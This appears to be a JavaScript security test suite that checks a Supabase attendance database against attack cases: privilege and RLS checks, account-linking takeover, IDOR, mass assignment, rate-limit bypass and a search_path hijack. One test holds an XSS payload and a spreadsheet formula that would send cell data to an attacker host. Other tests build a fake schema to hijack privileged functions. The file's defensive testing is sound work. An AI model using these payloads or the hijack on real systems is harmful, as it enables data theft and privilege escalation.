// Security attack cases against supabase/schema.sql (security/ATTACKS.md). Uses the tester's harness read-only.
// Cases the tester already covers in tests/db/*.test.js are not repeated here.
// `todo` = a known open finding in security/REVIEW.md: it runs and reports, but does not fail CI until fixed.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import { world, rejectsWith, denied, SKIP, row, addDays, sundayOnOrBefore } from '../tests/db/harness.js';

const CODES = ['not_registered', 'inactive', 'forbidden', 'rate_limited', 'too_many_rows', 'range_too_large',
  'wfh_not_allowed', 'last_hr', 'unknown_code', 'duplicate', 'invalid_input', 'date_locked'];

/** Fails with one of the contract error codes, never a raw Postgres message. */
const rejectsWithContractCode = (promise) =>
  assert.rejects(promise, (e) => {
    assert.ok(CODES.includes(e.message), `raw error leaked: ${e.code} ${e.message}`);
    return true;
  });

/** Run one statement as `authenticated` with hand-made JWT claims (what the harness `who` cannot express). */
const asClaims = (db, claims, text, params = []) =>
  db.pg.transaction(async (tx) => {
    await tx.query(`select set_config('request.jwt.claims', $1, true)`, [JSON.stringify(claims)]);
    await tx.exec('set local role authenticated');
    return (await tx.query(text, params)).rows;
  });

const userIdOf = async (db, profileId) => (await db.sql('select user_id from public.profiles where id = $1', [profileId]))[0].user_id;
const yesterday = async (db) => addDays(await db.today(), -1);

describe('C: catalog checks the tester does not make', { skip: SKIP }, () => {
  test('C-01 anon and authenticated hold no column or sequence privileges beyond SELECT on profiles and status_codes', async (t) => {
    const { db } = await world(t);
    const rows = await db.sql(`
      select c.oid::regclass::text as obj, r.role
      from pg_class c join pg_namespace n on n.oid = c.relnamespace
      cross join (values ('anon'), ('authenticated')) r(role)
      where n.nspname in ('public','private')
        and ((c.relkind in ('r','p','v','m','f')
              and (has_any_column_privilege(r.role, c.oid, 'INSERT,UPDATE,REFERENCES')
                   or (r.role = 'anon' and has_any_column_privilege(r.role, c.oid, 'SELECT'))
                   or (r.role = 'authenticated' and has_any_column_privilege(r.role, c.oid, 'SELECT')
                       and c.oid not in ('public.profiles'::regclass, 'public.status_codes'::regclass))))
          or (case when c.relkind = 'S' then has_sequence_privilege(r.role, c.oid, 'USAGE,SELECT,UPDATE') else false end))`);
    assert.deepEqual(rows, []);
  });

  test('C-02 policies are SELECT only, TO authenticated, never USING (true)', async (t) => {
    const { db } = await world(t);
    const rows = await db.sql(`select tablename, policyname from pg_policies where schemaname = 'public'
      and (roles && array['public','anon']::name[] or qual = 'true' or cmd <> 'SELECT')`);
    assert.deepEqual(rows, []);
  });

  test('C-03 no view or materialized view in public bypasses RLS', async (t) => {
    const { db } = await world(t);
    const rows = await db.sql(`select c.oid::regclass::text as v from pg_class c where c.relnamespace = 'public'::regnamespace
      and (c.relkind = 'm' or (c.relkind = 'v' and not coalesce('security_invoker=true' = any(c.reloptions), false)))`);
    assert.deepEqual(rows, []);
  });

  test('C-04 the audit trigger is enabled for insert, update and delete', async (t) => {
    const { db } = await world(t);
    const [r] = await db.sql(`select coalesce(bit_or(tgtype::int) & 28 = 28, false) as ok from pg_trigger
      where tgrelid = 'public.attendance'::regclass and not tgisinternal and tgenabled <> 'D'`);
    assert.equal(r.ok, true);
  });
});

describe('L: identity linking attacks', { skip: SKIP }, () => {
  test('L-03 an anonymous sign-in session cannot link', async (t) => {
    const w = await world(t);
    const claims = { sub: randomUUID(), role: 'authenticated', is_anonymous: true,
      app_metadata: { provider: 'anonymous', providers: ['anonymous'] } };
    await rejectsWith(asClaims(w.db, claims, 'select public.link_profile()'), 'not_registered');
  });

  test('L-04 a Google session without an email claim (missing or empty) links nothing', async (t) => {
    const w = await world(t);
    const x = await w.db.addUser({ email: null });
    for (const email of [undefined, '']) {
      const claims = { sub: x.sub, role: 'authenticated', email, app_metadata: { provider: 'google', providers: ['google'] } };
      await rejectsWith(asClaims(w.db, claims, 'select public.link_profile()'), 'not_registered');
    }
    assert.equal((await w.db.sql('select count(*)::int as n from public.profiles where user_id = $1', [x.sub]))[0].n, 0);
  });

  test('L-12 provider "google" in user_metadata (user-writable) does not count', async (t) => {
    const w = await world(t);
    const x = await w.db.addUser({ email: 'una.unlinked@example.com', provider: 'email' });
    const claims = { sub: x.sub, role: 'authenticated', email: 'una.unlinked@example.com',
      app_metadata: { provider: 'email', providers: ['email'] },
      user_metadata: { provider: 'google', email_verified: true } };
    await rejectsWith(asClaims(w.db, claims, 'select public.link_profile()'), 'not_registered');
    assert.equal(await userIdOf(w.db, w.unlinked.id), null);
  });

  test('L-05 (F-01) a Google user who changed their Auth email to an unlinked profile\'s address cannot take it over',
    async (t) => {
      const w = await world(t);
      // auth.users.email (and so the JWT) was changed with updateUser; the verified Google identity still says mallory.
      const mallory = await w.db.addUser({ email: 'mallory@example.com', jwtEmail: 'una.unlinked@example.com' });
      await rejectsWith(w.db.rpc(mallory, 'link_profile'), 'not_registered');
      assert.equal(await userIdOf(w.db, w.unlinked.id), null);
    });

  test('L-06 positive control: the real owner, whose Google identity has the profile email, still links', async (t) => {
    const w = await world(t);
    const una = await w.db.addUser({ email: 'una.unlinked@example.com' });
    const p = await w.db.rpc(una, 'link_profile');
    assert.equal(p.id, w.unlinked.id);
    assert.equal(await userIdOf(w.db, w.unlinked.id), una.sub);
  });

  test('L-07 (F-01) a Google identity with an unverified email cannot link',
    async (t) => {
      const w = await world(t);
      const x = await w.db.addUser({ email: 'una.unlinked@example.com', emailVerified: false });
      await rejectsWith(w.db.rpc(x, 'link_profile'), 'not_registered');
    });

  test('L-14 (F-07) the link audit row records which Auth user linked',
    async (t) => {
      const w = await world(t);
      const una = await w.db.addUser({ email: 'una.unlinked@example.com' });
      await w.db.rpc(una, 'link_profile');
      const [a] = await w.db.auditFor(w.unlinked, 'link');
      assert.match(a.new_value ?? '', new RegExp(una.sub));
    });
});

describe('I: IDOR and escalation through RPC arguments', { skip: SKIP }, () => {
  test('I-03 a non-existent id is forbidden like an invisible one (no existence oracle)', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    for (const who of [w.e1, w.sup]) {
      await rejectsWith(w.db.rpc(who, 'get_attendance', { p_from: D, p_to: D, p_employee: randomUUID() }), 'forbidden');
      await rejectsWith(w.db.rpc(who, 'get_comp_off', { p_employee: randomUUID() }), 'forbidden');
    }
  });

  test('I-05 get_comp_off: no reading other people\'s balances', async (t) => {
    const w = await world(t);
    await rejectsWith(w.db.rpc(w.e1, 'get_comp_off', { p_employee: w.e2.id }), 'forbidden');
    await rejectsWith(w.db.rpc(w.sup, 'get_comp_off', { p_employee: w.e4.id }), 'forbidden');
    await rejectsWith(w.db.rpc(w.sup, 'get_comp_off', { p_employee: w.hr.id }), 'forbidden');
    const mine = await w.db.rpc(w.e1, 'get_comp_off');
    assert.deepEqual(mine.map((r) => r.employee_id), [w.e1.id]);
    const team = (await w.db.rpc(w.sup, 'get_comp_off')).map((r) => r.employee_id).sort();
    assert.deepEqual(team, [w.sup.id, w.e1.id, w.e2.id, w.wfh.id, w.off.id].sort());
  });

  test('I-06 a demoted supervisor loses the team in get_comp_off and get_attendance too', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    await w.db.seedAttendance(w.e1, D, 'P');
    await w.db.rpc(w.hr, 'set_role', { p_profile: w.sup.id, p_role: 'employee' });
    await rejectsWith(w.db.rpc(w.sup, 'get_comp_off', { p_employee: w.e1.id }), 'forbidden');
    assert.deepEqual((await w.db.rpc(w.sup, 'get_comp_off')).map((r) => r.employee_id), [w.sup.id]);
    assert.deepEqual(await w.db.rpc(w.sup, 'get_attendance', { p_from: D, p_to: D }), []);
  });

  test('I-08 a Google user without a profile gets not_registered from every RPC; a deactivated one gets inactive', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    const calls = {
      get_attendance: { p_from: D, p_to: D }, get_comp_off: {}, save_day: { p_date: D, p_rows: [row(w.e1, 'P')] },
      upsert_employee: { p: { email: 'x@example.com', full_name: 'X', emp_code: 'X1' } },
      set_active: { p_profile: w.e1.id, p_active: false }, set_role: { p_profile: w.e1.id, p_role: 'hr' },
      set_supervisor: { p_employee: w.e1.id, p_supervisor: null },
      upsert_status_code: { p: { code: 'ZZ', label: 'Zed' } }, get_audit: { p_from: D, p_to: D },
    };
    for (const [name, args] of Object.entries(calls)) {
      await rejectsWith(w.db.rpc(w.stranger, name, args), 'not_registered');
      await rejectsWith(w.db.rpc(w.off, name, args), 'inactive');
    }
  });

  test('I-09 / I-10 employees and supervisors are forbidden every HR RPC; nothing changes', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    for (const who of [w.e1, w.sup]) {
      const calls = {
        upsert_employee: { p: { id: w.e4.id, email: 'evil@example.com' } },
        set_active: { p_profile: w.hr.id, p_active: false },
        set_role: { p_profile: who.id, p_role: 'hr' },
        set_supervisor: { p_employee: w.e4.id, p_supervisor: w.sup.id },
        upsert_status_code: { p: { code: 'CO', present_value: 1, is_comp_off: false } },
        get_audit: { p_from: D, p_to: D },
      };
      for (const [name, args] of Object.entries(calls)) await rejectsWith(w.db.rpc(who, name, args), 'forbidden');
    }
    const [e4] = await w.db.sql('select email, supervisor_id from public.profiles where id = $1', [w.e4.id]);
    assert.deepEqual(e4, { email: 'eva.four@example.com', supervisor_id: w.sup2.id });
    const [co] = await w.db.sql(`select present_value::text as v, is_comp_off from public.status_codes where code = 'CO'`);
    assert.deepEqual(co, { v: '0.0', is_comp_off: true });
  });

  test('I-11 a null date range is an error, never "all rows"', async (t) => {
    const w = await world(t);
    for (const [p_from, p_to] of [[null, null], [null, '2026-12-01'], ['2026-12-01', null]]) {
      await rejectsWith(w.db.rpc(w.hr, 'get_attendance', { p_from, p_to }), 'invalid_input');
      await rejectsWith(w.db.rpc(w.hr, 'get_audit', { p_from, p_to }), 'invalid_input');
    }
  });
});

describe('S: save_day abuse', { skip: SKIP }, () => {
  test('S-06 mass assignment: marked_by, att_date, updated_at and id in a row are ignored; the audit names the caller', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    await w.db.rpc(w.sup, 'save_day', { p_date: D, p_rows: [{
      employee_id: w.e1.id, status: 'A', note: 'x', marked_by: w.hr.id, att_date: '2020-01-01',
      updated_at: '2000-01-01T00:00:00Z', id: 1, changed_by: w.hr.id }] });
    const rows = await w.db.attendanceOf(w.e1);
    assert.deepEqual(rows, [{ att_date: D, status: 'A', note: 'x', marked_by: w.sup.id }]);
    const [u] = await w.db.sql('select updated_at > now() - interval \'5 minutes\' as recent from public.attendance where employee_id = $1', [w.e1.id]);
    assert.equal(u.recent, true);
    const audit = await w.db.auditFor(w.e1);
    assert.equal(audit.at(-1).changed_by, w.sup.id);
  });

  test('S-07 odd shapes give a contract error code, never a raw Postgres message', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    const shapes = ['{}', '"x"', '1', '[1, 2]', '[[]]', '["x"]', '[null]',
      JSON.stringify([{ employee_id: { a: 1 }, status: 'P' }]),
      JSON.stringify([{ employee_id: w.e1.id, status: { a: 1 } }]),
      JSON.stringify([{ employee_id: 'abc', status: 'P' }])];
    for (const p_rows of shapes) {
      await rejectsWithContractCode(w.db.rpc(w.hr, 'save_day', { p_date: D, p_rows }));
    }
    await rejectsWithContractCode(w.db.rpc(w.hr, 'upsert_employee', { p: '[]' }));
    await rejectsWithContractCode(w.db.rpc(w.hr, 'upsert_employee', { p: { id: 'abc' } }));
    await rejectsWithContractCode(w.db.rpc(w.hr, 'upsert_status_code', { p: { code: 'ZZ', label: 'Z', sort: 'x' } }));
    assert.deepEqual(await w.db.attendanceOf(w.e1), []);
    // Lenient Postgres casts (REVIEW.md Info): accepted, stored as plain text/boolean, never a raw error.
    await w.db.rpc(w.hr, 'save_day', { p_date: D, p_rows: [{ employee_id: w.e1.id, status: 'P', note: ['x'] }] });
    assert.equal((await w.db.attendanceOf(w.e1))[0].note, '["x"]');
    const p = await w.db.rpc(w.hr, 'upsert_employee', { p: { email: 'n@example.com', full_name: 'N', emp_code: 'N1', wfh_eligible: 'yes' } });
    assert.equal(p.wfh_eligible, true);
  });

  test('S-08 the same employee twice in one call: no raw error, one row, last one wins', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    await w.db.rpc(w.hr, 'save_day', { p_date: D, p_rows: [row(w.e1, 'P'), row(w.e1, 'A')] });
    assert.deepEqual((await w.db.attendanceOf(w.e1)).map((r) => r.status), ['A']);
  });

  test('S-12 XSS and formula payloads are stored verbatim (the page and toCsv must neutralise them)', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    const notes = ['<img src=x onerror=alert(1)>', '=HYPERLINK("https://evil.example/?d="&B2,"Open")'];
    await w.db.rpc(w.hr, 'save_day', { p_date: D, p_rows: [row(w.e1, 'P', notes[0]), row(w.e2, 'P', notes[1])] });
    const got = await w.db.rpc(w.hr, 'get_attendance', { p_from: D, p_to: D });
    assert.deepEqual(got.map((r) => r.note).sort(), [...notes].sort());
  });

  test('S-13 (F-04) a supervisor cannot back-date a team member onto an old Sunday to mint comp-off',
    async (t) => {
      const w = await world(t);
      const oldSunday = sundayOnOrBefore(addDays(await w.db.today(), -60));
      await rejectsWithContractCode(w.db.rpc(w.sup, 'save_day', { p_date: oldSunday, p_rows: [row(w.e1, 'P')] }));
      assert.equal((await w.db.rpc(w.e1, 'get_comp_off'))[0].earned, 0);
    });
});

describe('R: rate limit bypasses', { skip: SKIP }, () => {
  test('R-04 changing the arguments does not reset the read limit', async (t) => {
    const w = await world(t);
    const T = await w.db.today();
    for (let i = 0; i < 60; i++) {
      await w.db.rpc(w.e1, 'get_attendance', { p_from: addDays(T, -(i % 30)), p_to: T, p_employee: i % 2 ? w.e1.id : null });
    }
    await rejectsWith(w.db.rpc(w.e1, 'get_attendance', { p_from: T, p_to: T }), 'rate_limited');
  });

  test('R-06 (F-05) write limits are per user, not per RPC: 30 save_day calls exhaust the write budget',
    async (t) => {
      const w = await world(t);
      const D = await yesterday(w.db);
      for (let i = 0; i < 30; i++) await w.db.rpc(w.hr, 'save_day', { p_date: D, p_rows: [row(w.e1, 'P')] });
      await rejectsWith(w.db.rpc(w.hr, 'upsert_status_code', { p: { code: 'ZZ', label: 'Zed' } }), 'rate_limited');
    });

  test('R-07 accepted risk, documented: refused calls are not counted', async (t) => {
    const w = await world(t);
    const D = await yesterday(w.db);
    for (let i = 0; i < 70; i++) {
      await rejectsWith(w.db.rpc(w.e1, 'get_attendance', { p_from: D, p_to: D, p_employee: w.e2.id }), 'forbidden');
    }
    assert.deepEqual(await w.db.rpc(w.e1, 'get_attendance', { p_from: D, p_to: D }), []);
  });
});

describe('D: SECURITY DEFINER search_path hijack', { skip: SKIP }, () => {
  const evil = (db) => db.exec('create schema evil; grant usage, create on schema evil to authenticated;');

  test('D-01 a fake evil.profiles saying "I am HR" earlier on the search_path changes nothing', async (t) => {
    const w = await world(t);
    await evil(w.db);
    const attempt = (call, params = []) => w.db.as(w.e1, async (tx) => {
      await tx.sql(`create table evil.profiles (id uuid, user_id uuid, email text, full_name text, emp_code text,
        department text, role text, supervisor_id uuid, wfh_eligible boolean, active boolean, created_at timestamptz)`);
      await tx.sql(`insert into evil.profiles values ($1, $2, 'eve.one@example.com', 'Eve One', 'E1', null, 'hr', null, true, true, now())`,
        [w.e1.id, w.e1.sub]);
      await tx.sql('set local search_path = evil, pg_catalog, public');
      return tx.sql(call, params);
    });
    await rejectsWith(attempt('select public.get_audit(current_date - 1, current_date, null, 200, 0)'), 'forbidden');
    await rejectsWith(attempt(`select public.set_role($1, 'hr')`, [w.e1.id]), 'forbidden');
    assert.equal((await w.db.sql('select role from public.profiles where id = $1', [w.e1.id]))[0].role, 'employee');
  });

  test('D-02 a fake evil.lower() returning the victim\'s email does not let link_profile claim the profile', async (t) => {
    const w = await world(t);
    await evil(w.db);
    const attempt = w.db.as(w.stranger, async (tx) => {
      await tx.sql(`create function evil.lower(text) returns text language sql as $$ select 'una.unlinked@example.com' $$`);
      await tx.sql('set local search_path = evil, pg_catalog, public');
      return tx.sql('select public.link_profile()');
    });
    await rejectsWith(attempt, 'not_registered');
    assert.equal(await userIdOf(w.db, w.unlinked.id), null);
  });
});

describe('P: what PostgREST reads would expose', { skip: SKIP }, () => {
  test('P-01 embedding the supervisor (left join on profiles) shows nothing about them to an employee', async (t) => {
    const w = await world(t);
    const rows = await w.db.query(w.e1, `select p.id, s.id as boss, s.email as boss_email
      from public.profiles p left join public.profiles s on s.id = p.supervisor_id`);
    assert.deepEqual(rows, [{ id: w.e1.id, boss: null, boss_email: null }]);
  });

  test('P-02 row counts leak nothing: an employee counts 1 profile, a stranger 0', async (t) => {
    const w = await world(t);
    assert.equal((await w.db.query(w.e1, 'select count(*)::int as n from public.profiles'))[0].n, 1);
    assert.equal((await w.db.query(w.stranger, 'select count(*)::int as n from public.profiles'))[0].n, 0);
    await denied(w.db.query('anon', 'select count(*) from public.profiles'));
  });

  test('P-04 private helpers called directly answer only for the caller (no oracle beyond the visibility rule)', async (t) => {
    const w = await world(t);
    const [r] = await w.db.query(w.e1, 'select private.can_see($1) as other, private.can_see($2) as self, private.my_id() as me', [w.hr.id, w.e1.id]);
    assert.deepEqual(r, { other: false, self: true, me: w.e1.id });
    await denied(w.db.query(w.e1, `select private.check_rate('get_attendance', 1000000)`));
    await denied(w.db.query(w.e1, `select private.guard_last_hr($1)`, [w.hr.id]));
  });
});

describe('A: what anon can run', { skip: SKIP }, () => {
  test('A-01 (S-02) anon runs no SECURITY DEFINER code, and ping still answers ok', async (t) => {
      const w = await world(t);
      assert.equal(await w.db.rpc('anon', 'ping'), 'ok');
      const rows = await w.db.sql(`select p.oid::regprocedure::text as f from pg_proc p join pg_namespace n on n.oid = p.pronamespace
                                    where n.nspname in ('public', 'private') and p.prosecdef and has_function_privilege('anon', p.oid, 'execute')`);
      assert.deepEqual(rows, []);
    });
});

// The daily backup (private repo ippe-attendance-backups) connects as backup_reader: its reach is what a leaked SUPABASE_BACKUP_DB_URL exposes (T-64).
describe('B: backup_reader reach (private-repo backup, T-64)', { skip: SKIP }, () => {
  const TABLES = ['public.attendance', 'public.attendance_audit', 'public.profiles', 'public.status_codes'];
  const landed = async (t, db) => (await db.sql(`select 1 from pg_roles where rolname = 'backup_reader'`)).length > 0
    || (t.todo('B-03: role backup_reader has not landed in supabase/schema.sql'), false);
  const asReader = (db, text) => db.pg.transaction(async (tx) => { await tx.exec('set local role backup_reader'); return (await tx.query(text)).rows; });

  test('B-01 backup_reader is NOLOGIN in git, has no admin attribute, and no API role is a member of it or it of them', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    const [r] = await w.db.sql(`select rolcanlogin, rolsuper, rolcreaterole, rolcreatedb, rolreplication from pg_roles where rolname = 'backup_reader'`);
    assert.deepEqual(r, { rolcanlogin: false, rolsuper: false, rolcreaterole: false, rolcreatedb: false, rolreplication: false });
    const links = await w.db.sql(`select a.rolname as member, b.rolname as of from pg_auth_members m join pg_roles a on a.oid = m.member
                                   join pg_roles b on b.oid = m.roleid where 'backup_reader' in (a.rolname, b.rolname)`);
    // Only the creating admin may hold it (Postgres 16+ records that); anon/authenticated holding it would expose every row.
    assert.deepEqual(links.filter((l) => !(l.of === 'backup_reader' && ['postgres', 'supabase_admin'].includes(l.member))), []);
  });

  test('B-02 privileges: SELECT on exactly the four tables; no write, function, sequence, private or auth access', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    const rel = (priv) => w.db.sql(`select n.nspname || '.' || c.relname as t from pg_class c join pg_namespace n on n.oid = c.relnamespace
      where c.relkind in ('r', 'v', 'm', 'p', 'f') and n.nspname not in ('pg_catalog', 'information_schema')
        and has_any_column_privilege('backup_reader', c.oid, '${priv}') order by 1`);
    assert.deepEqual((await rel('SELECT')).map((r) => r.t), TABLES);
    assert.deepEqual(await rel('INSERT, UPDATE, REFERENCES'), []);
    assert.deepEqual(await w.db.sql(`select c.relname from pg_class c join pg_namespace n on n.oid = c.relnamespace where n.nspname not in ('pg_catalog', 'information_schema')
      and ((c.relkind in ('r', 'p') and has_table_privilege('backup_reader', c.oid, 'DELETE, TRUNCATE, TRIGGER'))
        or (c.relkind = 'S' and has_sequence_privilege('backup_reader', c.oid, 'USAGE, UPDATE')))`), []);
    assert.deepEqual(await w.db.sql(`select p.oid::regprocedure::text as f from pg_proc p join pg_namespace n on n.oid = p.pronamespace
      where n.nspname in ('public', 'private') and has_function_privilege('backup_reader', p.oid, 'EXECUTE')`), []);
    const [s] = await w.db.sql(`select has_schema_privilege('backup_reader', 'private', 'USAGE') as private, has_schema_privilege('backup_reader', 'auth', 'USAGE') as auth,
      (select count(*)::int from pg_namespace where has_schema_privilege('backup_reader', oid, 'CREATE')) as creates`);
    assert.deepEqual(s, { private: false, auth: false, creates: 0 });
  });

  test('B-03 as backup_reader: every row of the four tables is readable (RLS hides none); writes, RPCs, private and auth are refused', async (t) => {
    const w = await world(t);
    if (!(await landed(t, w.db))) return;
    await w.db.rpc(w.hr, 'save_day', { p_date: await yesterday(w.db), p_rows: [row(w.e1, 'P')] }); // gives attendance and audit rows
    for (const tbl of TABLES) {
      const [{ n }] = await w.db.sql(`select count(*)::int as n from ${tbl}`);
      assert.ok(n > 0, `${tbl} has fixture rows`);
      assert.deepEqual(await asReader(w.db, `select count(*)::int as n from ${tbl}`), [{ n }], `${tbl}: backup_reader must see every row`);
    }
    for (const q of [`insert into public.status_codes (code, label) values ('ZZ', 'x')`, `update public.profiles set full_name = 'x'`,
      `delete from public.attendance`, `select public.get_comp_off()`, `select public.ping()`, `select count(*) from private.rate_log`,
      `select count(*) from auth.users`, `select count(*) from auth.identities`]) {
      await denied(asReader(w.db, q));
    }
  });
});
